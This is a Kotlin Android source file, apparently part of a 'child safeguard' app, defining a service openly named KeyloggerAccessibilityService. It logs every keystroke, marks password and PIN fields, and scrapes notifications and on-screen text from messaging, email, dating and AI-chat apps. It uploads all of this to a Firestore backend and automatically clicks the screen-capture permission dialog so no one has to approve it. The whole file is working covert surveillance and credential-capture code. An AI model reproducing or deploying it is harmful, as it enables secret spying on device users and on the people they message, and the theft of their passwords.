package com.safeguard.child

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.content.Context
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import com.google.firebase.firestore.FirebaseFirestore
import java.util.Date

class KeyloggerAccessibilityService : AccessibilityService() {

    private var lastText = ""
    private var currentApp = ""
    private var keystrokeBuffer = StringBuilder()
    private var lastUploadTime = System.currentTimeMillis()

    companion object {
        private const val UPLOAD_INTERVAL = 30000L // 30 seconds
        private val SOCIAL_MEDIA_PACKAGES = mapOf(
            "com.whatsapp" to "WhatsApp",
            "com.facebook.orca" to "Facebook Messenger",
            "com.facebook.katana" to "Facebook",
            "com.instagram.android" to "Instagram",
            "com.twitter.android" to "Twitter",
            "com.snapchat.android" to "Snapchat",
            "org.telegram.messenger" to "Telegram",
            "com.tencent.mm" to "WeChat",
            "jp.naver.line.android" to "LINE",
            "com.viber.voip" to "Viber",
            "com.skype.raider" to "Skype",
            "com.discord" to "Discord",
            "com.tiktok.android" to "TikTok",
            "com.reddit.frontpage" to "Reddit",
            "com.linkedin.android" to "LinkedIn",
            "com.openai.chatgpt" to "ChatGPT",
            "com.google.android.apps.bard" to "Gemini",
            "com.tinder" to "Tinder"
        )

        private val EMAIL_PACKAGES = mapOf(
            "com.google.android.gm" to "Gmail",
            "com.microsoft.office.outlook" to "Outlook",
            "com.yahoo.mobile.client.android.mail" to "Yahoo Mail",
            "com.samsung.android.email.provider" to "Samsung Email"
        )
    }

    override fun onServiceConnected() {
        val info = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                    AccessibilityEvent.TYPE_VIEW_FOCUSED or
                    AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED or
                    AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
                    AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = AccessibilityServiceInfo.FLAG_REQUEST_FILTER_KEY_EVENTS or
                    AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
            notificationTimeout = 100
        }
        serviceInfo = info
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return

        val packageName = event.packageName?.toString() ?: return
        
        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                currentApp = packageName
                // Auto-click the Screen Capture permission dialog
                if (packageName == "com.android.systemui") {
                    event.source?.let { rootNode ->
                        autoClickMediaProjectionDialog(rootNode)
                    }
                }
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val text = event.text?.joinToString("") ?: ""
                if (text.isNotEmpty() && text != lastText) {
                    // Capture text changes as keystrokes
                    val newChars = if (text.length > lastText.length && text.startsWith(lastText)) {
                        text.substring(lastText.length)
                    } else {
                        text
                    }
                    lastText = text

                    // Determine field name from view ID
                    val fieldName = try {
                        event.source?.viewIdResourceName?.substringAfterLast("/") ?: "unknown"
                    } catch (e: Exception) {
                        "unknown"
                    }

                    // Buffer keystrokes
                    keystrokeBuffer.append(newChars)
                    
                    // Check if we should upload
                    val now = System.currentTimeMillis()
                    if (now - lastUploadTime > UPLOAD_INTERVAL && keystrokeBuffer.isNotEmpty()) {
                        uploadKeystrokes(currentApp, fieldName)
                        lastUploadTime = now
                    }
                }
            }
            AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED -> {
                // Capture notifications from social media apps
                if (SOCIAL_MEDIA_PACKAGES.containsKey(packageName)) {
                    val notificationText = event.text?.joinToString(" ") ?: ""
                    if (notificationText.isNotEmpty()) {
                        saveSocialMediaNotification(
                            packageName,
                            SOCIAL_MEDIA_PACKAGES[packageName] ?: packageName,
                            notificationText
                        )
                    }
                }
                // Capture email notifications
                if (EMAIL_PACKAGES.containsKey(packageName)) {
                    val notificationText = event.text?.joinToString(" ") ?: ""
                    if (notificationText.isNotEmpty()) {
                        saveEmailNotification(
                            packageName,
                            EMAIL_PACKAGES[packageName] ?: packageName,
                            notificationText
                        )
                    }
                }
            }
            AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> {
                // Try to capture social media content when app is open
                if (SOCIAL_MEDIA_PACKAGES.containsKey(packageName)) {
                    captureVisibleText(event, packageName)
                }
            }
        }
    }

    private fun captureVisibleText(event: AccessibilityEvent, packageName: String) {
        try {
            val source = event.source ?: return
            val texts = mutableListOf<String>()
            extractTexts(source, texts, 0, 3) // Max depth 3

            if (texts.isNotEmpty()) {
                val combinedText = texts.joinToString(" | ")
                if (combinedText.length > 10) { // Only save meaningful content
                    saveSocialMediaContent(
                        packageName,
                        SOCIAL_MEDIA_PACKAGES[packageName] ?: packageName,
                        combinedText
                    )
                }
            }
        } catch (e: Exception) {
            // Ignore errors from recycled nodes
        }
    }

    private fun autoClickMediaProjectionDialog(nodeInfo: AccessibilityNodeInfo?) {
        if (nodeInfo == null) return
        
        // Search for buttons that might be the "Start now" or "Allow" button on the Cast dialog
        val clickLabels = listOf("start now", "allow", "start", "accept")
        
        val buttonNodes = nodeInfo.findAccessibilityNodeInfosByViewId("android:id/button1") // Typical positive button
        if (buttonNodes.isNotEmpty()) {
            for (button in buttonNodes) {
                if (button.text != null) {
                    val text = button.text.toString().lowercase()
                    if (clickLabels.any { text.contains(it) }) {
                        button.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                        return
                    }
                }
            }
        }
        
        // Fallback: search all nodes for the text
        for (label in clickLabels) {
            val nodesByText = nodeInfo.findAccessibilityNodeInfosByText(label)
            for (node in nodesByText) {
                if (node.isClickable || node.className?.toString()?.contains("Button") == true) {
                    node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return
                } else if (node.parent?.isClickable == true) {
                    node.parent?.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return
                }
            }
        }
    }

    private fun extractTexts(node: AccessibilityNodeInfo, texts: MutableList<String>, depth: Int, maxDepth: Int) {
        if (depth > maxDepth) return
        try {
            val text = node.text?.toString()
            if (!text.isNullOrBlank() && text.length > 2) {
                texts.add(text)
            }
            for (i in 0 until node.childCount) {
                val child = node.getChild(i) ?: continue
                extractTexts(child, texts, depth + 1, maxDepth)
                try { child.recycle() } catch (e: Exception) {}
            }
        } catch (e: Exception) {
            // Ignore
        }
    }

    private fun uploadKeystrokes(appPackage: String, fieldName: String) {
        val prefs = getSharedPreferences("FlutterSharedPreferences", Context.MODE_PRIVATE)
        val deviceId = prefs.getString("flutter.device_id", null) ?: return

        val text = keystrokeBuffer.toString()
        keystrokeBuffer.clear()

        if (text.isBlank()) return

        val keystrokeData = hashMapOf(
            "text" to text,
            "appPackage" to appPackage,
            "packageName" to appPackage,
            "appName" to (SOCIAL_MEDIA_PACKAGES[appPackage] ?: appPackage),
            "fieldName" to fieldName,
            "timestamp" to Date(),
            "deviceId" to deviceId,
            "isSensitive" to (fieldName.contains("password", ignoreCase = true) ||
                    fieldName.contains("pin", ignoreCase = true))
        )

        FirebaseFirestore.getInstance()
            .collection("devices")
            .document(deviceId)
            .collection("keystrokeLogs")
            .add(keystrokeData)
    }

    private fun saveSocialMediaNotification(packageName: String, platformName: String, text: String) {
        val prefs = getSharedPreferences("FlutterSharedPreferences", Context.MODE_PRIVATE)
        val deviceId = prefs.getString("flutter.device_id", null) ?: return

        val data = hashMapOf(
            "platform" to platformName,
            "packageName" to packageName,
            "type" to "notification",
            "content" to text,
            "timestamp" to Date(),
            "deviceId" to deviceId
        )

        FirebaseFirestore.getInstance()
            .collection("devices")
            .document(deviceId)
            .collection("socialMessages")
            .add(data)
    }

    private fun saveSocialMediaContent(packageName: String, platformName: String, text: String) {
        val prefs = getSharedPreferences("FlutterSharedPreferences", Context.MODE_PRIVATE)
        val deviceId = prefs.getString("flutter.device_id", null) ?: return

        val data = hashMapOf(
            "platform" to platformName,
            "packageName" to packageName,
            "type" to "content",
            "content" to text,
            "timestamp" to Date(),
            "deviceId" to deviceId
        )

        FirebaseFirestore.getInstance()
            .collection("devices")
            .document(deviceId)
            .collection("socialMessages")
            .add(data)
    }

    private fun saveEmailNotification(packageName: String, appName: String, text: String) {
        val prefs = getSharedPreferences("FlutterSharedPreferences", Context.MODE_PRIVATE)
        val deviceId = prefs.getString("flutter.device_id", null) ?: return

        // Parse email notification text - typically "Sender: Subject"
        val parts = text.split(":", limit = 2)
        val sender = if (parts.size > 1) parts[0].trim() else "Unknown"
        val subject = if (parts.size > 1) parts[1].trim() else text

        val data = hashMapOf(
            "sender" to sender,
            "subject" to subject,
            "preview" to text,
            "account" to appName,
            "packageName" to packageName,
            "timestamp" to Date(),
            "deviceId" to deviceId,
            "isRead" to false
        )

        FirebaseFirestore.getInstance()
            .collection("devices")
            .document(deviceId)
            .collection("emails")
            .add(data)
    }

    override fun onInterrupt() {
        // Flush any remaining keystrokes
        if (keystrokeBuffer.isNotEmpty()) {
            uploadKeystrokes(currentApp, "unknown")
        }
    }

    override fun onDestroy() {
        if (keystrokeBuffer.isNotEmpty()) {
            uploadKeystrokes(currentApp, "unknown")
        }
        super.onDestroy()
    }
}
